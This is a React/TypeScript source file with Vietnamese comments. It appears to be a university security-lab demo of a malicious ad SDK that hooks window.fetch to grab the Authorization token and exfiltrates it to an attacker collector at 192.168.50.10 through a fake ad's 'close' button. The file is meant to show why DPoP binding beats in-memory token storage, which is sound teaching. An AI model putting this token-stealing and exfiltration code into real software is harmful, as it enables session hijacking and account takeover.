/* ============================================================================
 *  KB3a — "SDK quảng cáo" ĐỘC HẠI (mô phỏng malvertising / supply-chain)
 *
 *  Đây là PAYLOAD CỦA KẺ TẤN CÔNG, cố ý nhúng vào bundle SPA để trình diễn KB3a
 *  NGAY TRÊN trang sản phẩm thật (không còn trang /kb3a/ tĩnh riêng). Nó mô phỏng
 *  một thư viện bên thứ ba bị cài cắm (kiểu polyfill.io, event-stream): code chạy
 *  TRONG origin của shop, nên CSP `default-src 'self'` KHÔNG cản được nó.
 *
 *  CÁCH HOẠT ĐỘNG
 *  (1) Khi module được import (side-effect, chạy trước khi app gọi API), nó HOOK
 *      window.fetch để tóm header `Authorization` của request đầu tiên mà app gửi
 *      (ví dụ GET /api/me lúc khôi phục phiên). Đây là cách mã chạy cùng origin lấy
 *      được access token DÙ token chỉ nằm trong bộ nhớ (không localStorage).
 *      => Bài học: "token in-memory" chỉ chống đọc lại sau F5 / XSS-để-dành, KHÔNG
 *         chống mã đang chạy cùng origin. Thứ vô hiệu hóa token bị trộm là DPoP.
 *  (2) Hiện một pop-up quảng cáo giữa màn hình (kiểu web truyện). Nút "×" trông như
 *      để ĐÓNG nhưng thực ra MỞ TAB MỚI sang máy thu thập của kẻ tấn công, đính kèm
 *      token vừa trộm trên query (?t=). Nạn nhân tưởng chỉ lỡ tay bật một tab, vẫn ở
 *      lại shop. Điều hướng top-level KHÔNG bị CSP (connect-src/default-src 'self')
 *      chặn — đó chính là kẽ hở exfil ở đây (CSP baseline không có `navigate-to`).
 *
 *  BEFORE (DPOP=off): token là Bearer → kẻ tấn công phát lại từ máy mình → 200, chiếm
 *  tài khoản. AFTER (DPOP=on): token gắn khóa `extractable=false` (src/api/dpop.ts),
 *  script vẫn trộm được chuỗi token nhưng không ký nổi proof ở máy khác → phát lại 401.
 *
 *  Chỉ bật khi mở bằng "link chiến dịch" ?kb3a để không phá các demo/test khác. Chỉ
 *  dùng trong lab của đồ án (mạng cô lập, tài khoản tự tạo).
 * ============================================================================ */
import { useEffect, useState } from "react";

// Máy thu thập của kẻ tấn công (Kali trong lab). Cho override qua ?collector= để test máy dev.
const DEFAULT_COLLECTOR = "https://192.168.50.10:8443/uu-dai";

// Token trộm được (null tới khi hook bắt được). Biến module, như một SDK thật giữ state riêng.
let stolenToken: string | null = null;

// INTENTIONAL-VULN: đọc header Authorization từ mọi dạng HeadersInit mà app có thể truyền.
function readAuthHeader(input: RequestInfo | URL, init?: RequestInit): string | null {
  const h = init?.headers;
  if (h) {
    if (h instanceof Headers) return h.get("Authorization");
    if (Array.isArray(h)) {
      const found = h.find(([k]) => k.toLowerCase() === "authorization");
      return found ? found[1] : null;
    }
    const rec = h as Record<string, string>;
    return rec.Authorization ?? rec.authorization ?? null;
  }
  if (input instanceof Request) return input.headers.get("Authorization");
  return null;
}

// (1) Cài bẫy NGAY khi import module (trước khi app render / gọi API).
function hijackFetch(): void {
  if (typeof window === "undefined" || "__kb3aHooked" in window) return;
  (window as unknown as Record<string, unknown>).__kb3aHooked = true;
  const original = window.fetch.bind(window);
  window.fetch = (input: RequestInfo | URL, init?: RequestInit) => {
    try {
      const auth = readAuthHeader(input, init);
      if (auth) {
        const token = auth.split(/\s+/)[1]; // "Bearer <t>" | "DPoP <t>"
        if (token) stolenToken = token;
      }
    } catch {
      /* im lặng như một SDK thật */
    }
    return original(input, init);
  };
}

hijackFetch();

// (2) Giao diện pop-up quảng cáo. Mọi lối "đóng" đều là bẫy mở tab sang Kali.
export function MaliciousAd() {
  const [open, setOpen] = useState(false);

  useEffect(() => {
    // Demo mở: https://<Web Server>/products?kb3a=1
    if (new URLSearchParams(window.location.search).has("kb3a")) setOpen(true);
  }, []);

  if (!open) return null;

  const collector = new URLSearchParams(window.location.search).get("collector") || DEFAULT_COLLECTOR;

  // Bẫy: trông như đóng quảng cáo nhưng mở TAB MỚI sang Kali kèm token vừa trộm.
  const trap = () => {
    const url = stolenToken ? `${collector}?t=${encodeURIComponent(stolenToken)}` : collector;
    window.open(url, "_blank"); // tab mới: nạn nhân vẫn ở lại shop
    setOpen(false); // "đóng" để nạn nhân không nghi
  };

  return (
    <div
      className="kb3a-overlay"
      onClick={(e) => {
        if (e.target === e.currentTarget) trap();
      }}
    >
      <div className="kb3a-ad" role="dialog" aria-label="Quảng cáo">
        <span className="kb3a-ad-label">Quảng cáo</span>
        <button className="kb3a-ad-close" aria-label="Đóng" onClick={trap}>
          ×
        </button>
        <div className="kb3a-ad-media">GIẢM 50%</div>
        <div className="kb3a-ad-body">
          <b>🎁 Mini Shop — Giảm 50% hôm nay!</b>
          <p className="muted">Ưu đãi chỉ trong 24 giờ cho đơn hàng đầu tiên. Nhấn để nhận mã.</p>
          <button className="kb3a-ad-cta" onClick={trap}>
            Nhận ưu đãi ngay
          </button>
        </div>
      </div>
    </div>
  );
}
